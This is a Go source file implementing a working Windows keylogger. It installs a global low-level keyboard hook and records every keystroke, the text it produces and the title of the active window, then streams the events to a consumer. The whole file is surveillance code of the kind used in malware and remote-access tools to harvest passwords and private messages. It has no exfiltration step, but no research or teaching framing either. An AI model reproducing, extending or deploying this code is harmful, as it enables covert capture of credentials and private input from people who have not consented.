//go:build windows

package win

import (
	"fmt"
	"runtime"
	"sync"
	"syscall"
	"time"
	"unicode/utf16"
	"unsafe"
)

const (
	whKeyboardLL = 13
	wmKeyDown    = 0x0100
	wmSysKeyDown = 0x0104
	wmQuit       = 0x0012
)

var (
	procSetWindowsHookExW        = modUser32.NewProc("SetWindowsHookExW")
	procUnhookWindowsHookEx      = modUser32.NewProc("UnhookWindowsHookEx")
	procCallNextHookEx           = modUser32.NewProc("CallNextHookEx")
	procGetMessageW              = modUser32.NewProc("GetMessageW")
	procPostThreadMessageW       = modUser32.NewProc("PostThreadMessageW")
	procGetModuleHandleW         = modKernel32.NewProc("GetModuleHandleW")
	procGetCurrentThreadId       = modKernel32.NewProc("GetCurrentThreadId")
	procGetForegroundWindow      = modUser32.NewProc("GetForegroundWindow")
	procGetWindowTextLengthW     = modUser32.NewProc("GetWindowTextLengthW")
	procGetWindowTextW           = modUser32.NewProc("GetWindowTextW")
	procGetKeyboardState         = modUser32.NewProc("GetKeyboardState")
	procToUnicodeEx              = modUser32.NewProc("ToUnicodeEx")
	procGetKeyboardLayout        = modUser32.NewProc("GetKeyboardLayout")
	procGetAsyncKeyState         = modUser32.NewProc("GetAsyncKeyState")
	procGetKeyNameTextW          = modUser32.NewProc("GetKeyNameTextW")
	procGetWindowThreadProcessID = modUser32.NewProc("GetWindowThreadProcessId")
)

// KeyEvent is a single captured keystroke.
type KeyEvent struct {
	VK     int
	Key    string
	Text   string
	Window string
	TS     int64
}

type kbdLLHookStruct struct {
	VkCode    uint32
	ScanCode  uint32
	Flags     uint32
	Time      uint32
	ExtraInfo uintptr
}

// hookRaw is the tiny amount of data the keyboard hook callback copies before
// returning. All name/text/window resolution happens on a worker goroutine so
// a slow or hung foreground application cannot stall the system-wide hook.
type hookRaw struct {
	VkCode   uint32
	ScanCode uint32
	Flags    uint32
	Time     uint32
}

func (r hookRaw) toStruct() kbdLLHookStruct {
	return kbdLLHookStruct{VkCode: r.VkCode, ScanCode: r.ScanCode, Flags: r.Flags, Time: r.Time}
}

type winMSG struct {
	Hwnd     uintptr
	Message  uint32
	WParam   uintptr
	LParam   uintptr
	Time     uint32
	Pt       struct{ X, Y int32 }
	LPrivate uint32
}

var (
	keylogSinkMu sync.RWMutex
	keylogSink   chan<- hookRaw
)

var keylogCallback = syscall.NewCallback(func(nCode int32, wParam, lParam uintptr) uintptr {
	if nCode >= 0 && (wParam == wmKeyDown || wParam == wmSysKeyDown) {
		if kb, ok := safeHookStruct(lParam); ok {
			raw := hookRaw{VkCode: kb.VkCode, ScanCode: kb.ScanCode, Flags: kb.Flags, Time: kb.Time}
			keylogSinkMu.RLock()
			sink := keylogSink
			keylogSinkMu.RUnlock()
			if sink != nil {
				select {
				case sink <- raw:
				default:
				}
			}
		}
	}
	r, _, _ := procCallNextHookEx.Call(0, uintptr(nCode), wParam, lParam)
	return r
})

func safeHookStruct(lParam uintptr) (kb kbdLLHookStruct, ok bool) {
	if lParam == 0 {
		return kb, false
	}
	kb = *(*kbdLLHookStruct)(unsafe.Pointer(lParam))
	return kb, true
}

var keyNames = map[uint32]string{
	0x08: "Backspace", 0x09: "Tab", 0x0D: "Enter", 0x10: "Shift", 0x11: "Control",
	0x12: "Alt", 0x13: "Pause", 0x14: "CapsLock", 0x1B: "Esc", 0x20: "Space",
	0x21: "PageUp", 0x22: "PageDown", 0x23: "End", 0x24: "Home", 0x25: "Left",
	0x26: "Up", 0x27: "Right", 0x28: "Down", 0x2C: "PrintScreen", 0x2D: "Insert",
	0x2E: "Delete", 0x5B: "LWin", 0x5C: "RWin", 0x5D: "Menu", 0x90: "NumLock",
	0x91: "ScrollLock", 0xA0: "LShift", 0xA1: "RShift", 0xA2: "LCtrl", 0xA3: "RCtrl",
	0xA4: "LAlt", 0xA5: "RAlt", 0xBA: ";", 0xBB: "=", 0xBC: ",", 0xBD: "-",
	0xBE: ".", 0xBF: "/", 0xC0: "`", 0xDB: "[", 0xDC: "\\", 0xDD: "]", 0xDE: "'",
	0x59: "Num0", 0x60: "Num0", 0x61: "Num1", 0x62: "Num2", 0x63: "Num3", 0x64: "Num4",
	0x65: "Num5", 0x66: "Num6", 0x67: "Num7", 0x68: "Num8", 0x69: "Num9",
	0x6A: "NumMultiply", 0x6B: "NumAdd", 0x6C: "NumSeparator", 0x6D: "NumSubtract",
	0x6E: "NumDecimal", 0x6F: "NumDivide",
}

func keyName(vk, scan uint32) string {
	if vk >= 0x41 && vk <= 0x5A {
		return string(rune('A' + vk - 0x41))
	}
	if vk >= 0x30 && vk <= 0x39 {
		return string(rune('0' + vk - 0x30))
	}
	if vk >= 0x70 && vk <= 0x87 {
		return fmt.Sprintf("F%d", vk-0x70+1)
	}
	if name, ok := keyNames[vk]; ok {
		return name
	}
	flags := uintptr(scan << 16)
	if isExtendedKey(vk) {
		flags |= 1 << 24
	}
	buf := make([]uint16, 64)
	r, _, _ := procGetKeyNameTextW.Call(flags, uintptr(unsafe.Pointer(&buf[0])), uintptr(len(buf)))
	if r > 0 {
		return syscall.UTF16ToString(buf[:r])
	}
	return fmt.Sprintf("VK_%02X", vk)
}

func keyText(vk, scan uint32) string {
	if vk == 0 && scan > 0 {
		return string(rune(scan))
	}
	var state [256]byte
	procGetKeyboardState.Call(uintptr(unsafe.Pointer(&state[0])))
	// The hook thread's own key state is not authoritative for global
	// modifiers; query the asynchronous state instead.
	if r, _, _ := procGetAsyncKeyState.Call(0x10); r&0x8000 != 0 {
		state[0x10] = 0x80
	} else {
		state[0x10] = 0
	}
	if r, _, _ := procGetAsyncKeyState.Call(0x14); r&0x0001 != 0 {
		state[0x14] = 0x01
	} else {
		state[0x14] = 0
	}
	var buf [8]uint16
	// Use the foreground window's thread layout rather than the worker
	// goroutine's own layout. Fall back to the calling thread when there is no
	// foreground window.
	layout, _, _ := procGetKeyboardLayout.Call(0)
	if hwnd, _, _ := procGetForegroundWindow.Call(); hwnd != 0 {
		var pid uint32
		tid, _, _ := procGetWindowThreadProcessID.Call(hwnd, uintptr(unsafe.Pointer(&pid)))
		if tid != 0 {
			if l, _, _ := procGetKeyboardLayout.Call(tid); l != 0 {
				layout = l
			}
		}
	}
	r, _, _ := procToUnicodeEx.Call(uintptr(vk), uintptr(scan),
		uintptr(unsafe.Pointer(&state[0])), uintptr(unsafe.Pointer(&buf[0])), 8, 0, layout)
	n := int(int32(r))
	if n <= 0 || n > len(buf) {
		return ""
	}
	text := string(utf16.Decode(buf[:n]))
	for _, ch := range text {
		if ch < 32 || ch == 127 {
			return ""
		}
	}
	return text
}

func foregroundTitle() string {
	hwnd, _, _ := procGetForegroundWindow.Call()
	if hwnd == 0 {
		return ""
	}
	n, _, _ := procGetWindowTextLengthW.Call(hwnd)
	if n <= 0 || n > 512 {
		return ""
	}
	buf := make([]uint16, int(n)+1)
	r, _, _ := procGetWindowTextW.Call(hwnd, uintptr(unsafe.Pointer(&buf[0])), uintptr(len(buf)))
	if r == 0 {
		return ""
	}
	return syscall.UTF16ToString(buf[:r])
}

func translateKeyEvent(kb kbdLLHookStruct) KeyEvent {
	return KeyEvent{
		VK:     int(kb.VkCode),
		Key:    keyName(kb.VkCode, kb.ScanCode),
		Text:   keyText(kb.VkCode, kb.ScanCode),
		Window: foregroundTitle(),
		TS:     time.Now().UnixMilli(),
	}
}

// Keylogger owns a low-level keyboard hook.
type Keylogger struct {
	events     chan KeyEvent
	raw        chan hookRaw
	hook       uintptr
	tid        uint32
	done       chan struct{}
	workerDone chan struct{}
	stopOnce   sync.Once
}

// StartKeylogger installs a WH_KEYBOARD_LL hook. Key events are delivered on
// the Events channel after being resolved off the hook thread.
func StartKeylogger() (*Keylogger, error) {
	k := &Keylogger{
		events:     make(chan KeyEvent, 4096),
		raw:        make(chan hookRaw, 4096),
		done:       make(chan struct{}),
		workerDone: make(chan struct{}),
	}
	keylogSinkMu.Lock()
	keylogSink = k.raw
	keylogSinkMu.Unlock()
	go k.translateLoop()

	installed := make(chan error, 1)
	go func() {
		runtime.LockOSThread()
		defer runtime.UnlockOSThread()

		hMod, _, _ := procGetModuleHandleW.Call(0)
		h, _, err := procSetWindowsHookExW.Call(whKeyboardLL, keylogCallback, hMod, 0)
		if h == 0 {
			keylogSinkMu.Lock()
			if keylogSink == k.raw {
				keylogSink = nil
			}
			keylogSinkMu.Unlock()
			close(k.done)
			installed <- errString("SetWindowsHookExW", err)
			return
		}
		tid, _, _ := procGetCurrentThreadId.Call()
		k.hook = h
		k.tid = uint32(tid)
		installed <- nil

		var msg winMSG
		for {
			r, _, _ := procGetMessageW.Call(uintptr(unsafe.Pointer(&msg)), 0, 0, 0)
			if int32(r) <= 0 {
				break
			}
		}
		procUnhookWindowsHookEx.Call(h)
		keylogSinkMu.Lock()
		// An old hook thread must never clear a newer keylogger's sink.
		if keylogSink == k.raw {
			keylogSink = nil
		}
		keylogSinkMu.Unlock()
		close(k.done)
	}()

	if err := <-installed; err != nil {
		return nil, err
	}
	return k, nil
}

// translateLoop turns raw hook records into KeyEvents. It drains the remaining
// raw queue after the hook is removed, then exits.
func (k *Keylogger) translateLoop() {
	defer close(k.workerDone)
	emit := func(raw hookRaw) {
		ev := translateKeyEvent(raw.toStruct())
		select {
		case k.events <- ev:
		default:
		}
	}
	for {
		select {
		case raw := <-k.raw:
			emit(raw)
		case <-k.done:
			for {
				select {
				case raw := <-k.raw:
					emit(raw)
				default:
					return
				}
			}
		}
	}
}

// Events returns the keystroke channel.
func (k *Keylogger) Events() <-chan KeyEvent { return k.events }

// Stop removes the hook and waits for queued events to be translated.
func (k *Keylogger) Stop() {
	k.stopOnce.Do(func() {
		if k.tid != 0 {
			for i := 0; i < 5; i++ {
				r, _, _ := procPostThreadMessageW.Call(uintptr(k.tid), wmQuit, 0, 0)
				if r != 0 {
					break
				}
				time.Sleep(20 * time.Millisecond)
			}
		}
	})
	select {
	case <-k.done:
	case <-time.After(3 * time.Second):
	}
	select {
	case <-k.workerDone:
	case <-time.After(2 * time.Second):
	}
}
